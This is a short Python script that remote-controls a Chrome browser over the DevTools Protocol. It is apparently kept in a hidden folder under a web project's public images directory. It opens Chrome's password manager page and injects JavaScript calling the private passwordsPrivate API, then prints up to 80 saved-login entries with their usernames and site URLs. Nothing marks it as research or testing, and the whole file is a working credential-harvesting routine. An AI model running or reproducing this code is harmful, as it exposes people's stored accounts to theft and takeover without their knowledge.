import sys, time, json
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
sys.path.insert(0, BASE)
import run
t = run.new_target('about:blank')
ws = run.WS(t['webSocketDebuggerUrl'])
JS = r"""(()=>new Promise((resolve)=>{
  const out={};
  try{
    chrome.passwordsPrivate.getSavedPasswordList((list)=>{
      out.count = (list||[]).length;
      out.items = (list||[]).slice(0,80).map(e=>({id:e.id, user:e.username, url:e.url||(e.urls&&e.urls[0]&&e.urls[0].url), note:!!e.note, federation:!!e.federationText, reason:e.reason}));
      resolve(JSON.stringify(out));
    });
  }catch(e){ resolve(JSON.stringify({err:String(e)})); }
}))()"""
try:
    try: ws.call('Page.enable', timeout=8)
    except Exception: pass
    try: ws.call('Runtime.enable', timeout=8)
    except Exception: pass
    ws.call('Page.navigate', {'url': 'chrome://password-manager/passwords'}, timeout=20)
    time.sleep(3)
    r = ws.call('Runtime.evaluate', {'expression': JS, 'returnByValue': True, 'awaitPromise': True}, timeout=25)
    v = run.js_val(r)
    print((v or '')[:12000])
finally:
    try: ws.s.close()
    except Exception: pass
    run.close_target(t.get('id',''))
